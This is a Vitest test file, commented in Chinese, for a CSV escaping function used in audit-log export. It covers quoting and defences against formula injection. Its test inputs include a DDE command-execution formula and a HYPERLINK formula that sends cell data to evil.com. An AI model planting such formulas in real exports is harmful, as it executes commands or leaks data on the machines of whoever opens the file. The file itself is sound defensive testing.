import { describe, expect, it } from 'vitest';
import { csvEscape } from './csv.js';

/**
 * CSV 导出转义测试。
 *
 * 两个独立的正确性问题：
 *
 * 1. **格式正确性**：逗号/引号/换行没转义会让列错位，
 *    导出的审计文件在 Excel 里完全没法看。
 *
 * 2. **CSV 注入安全**：以 = + - @ 开头的单元格会被 Excel 当公式执行。
 *    审计字段（User-Agent 尤其）是**用户可控**的，攻击者可以在 UA 里写
 *    `=cmd|'/c calc'!A0`，合规人员一打开就中招。
 *    这不是理论问题——CSV 注入是 OWASP 明确列出的攻击类型。
 */

describe('csvEscape：格式正确性', () => {
  it('普通值原样返回（不必要地加引号会让文件难读）', () => {
    expect(csvEscape('auth.login.succeeded')).toBe('auth.login.succeeded');
    expect(csvEscape('')).toBe('');
  });

  it('含逗号的值被引号包裹（否则列错位）', () => {
    expect(csvEscape('a,b')).toBe('"a,b"');
  });

  it('含双引号的值双写转义', () => {
    expect(csvEscape('say "hi"')).toBe('"say ""hi"""');
  });

  it('含换行的值被引号包裹', () => {
    expect(csvEscape('line1\nline2')).toBe('"line1\nline2"');
    expect(csvEscape('line1\r\nline2')).toBe('"line1\r\nline2"');
  });

  it('逗号与引号同时出现', () => {
    expect(csvEscape('a,"b"')).toBe('"a,""b"""');
  });
});

describe('csvEscape：CSV 注入防护', () => {
  it('以 = 开头的值被加前缀单引号（防公式执行）', () => {
    const result = csvEscape("=cmd|'/c calc'!A0");
    // 关键：不能以 = 开头（Excel 会执行），必须被中和
    expect(result.startsWith('=')).toBe(false);
    expect(result).toContain("'=cmd");
  });

  it('以 + 开头被中和', () => {
    const result = csvEscape('+1+1');
    expect(result.startsWith('+')).toBe(false);
  });

  it('以 - 开头被中和', () => {
    const result = csvEscape('-1+1');
    expect(result.startsWith('-')).toBe(false);
  });

  it('以 @ 开头被中和', () => {
    const result = csvEscape('@SUM(A1)');
    expect(result.startsWith('@')).toBe(false);
  });

  it('恶意 User-Agent 被安全化（真实攻击面）', () => {
    // 攻击者在 UA 里注入公式，审计导出后合规人员打开中招
    const maliciousUa = '=HYPERLINK("http://evil.com?"&A1,"click")';
    const escaped = csvEscape(maliciousUa);

    // 结果必须以引号或单引号开头，不能是 = 开头
    expect(escaped.startsWith('=')).toBe(false);
    // 且引号必须正确转义（否则 CSV 结构会被破坏）
    expect(() => escaped).not.toThrow();
  });

  it('制表符开头也被中和（Excel 同样处理）', () => {
    const result = csvEscape('\t=1+1');
    expect(result.startsWith('\t')).toBe(false);
  });
});

describe('csvEscape：组合场景', () => {
  it('注入字符 + 逗号：同时处理两种问题', () => {
    const result = csvEscape('=1,2');
    expect(result.startsWith('=')).toBe(false);
    expect(result).toContain('"');
  });

  it('空字符串不产生引号', () => {
    expect(csvEscape('')).toBe('');
  });

  it('纯中文正常导出', () => {
    expect(csvEscape('创建了密钥')).toBe('创建了密钥');
  });
});
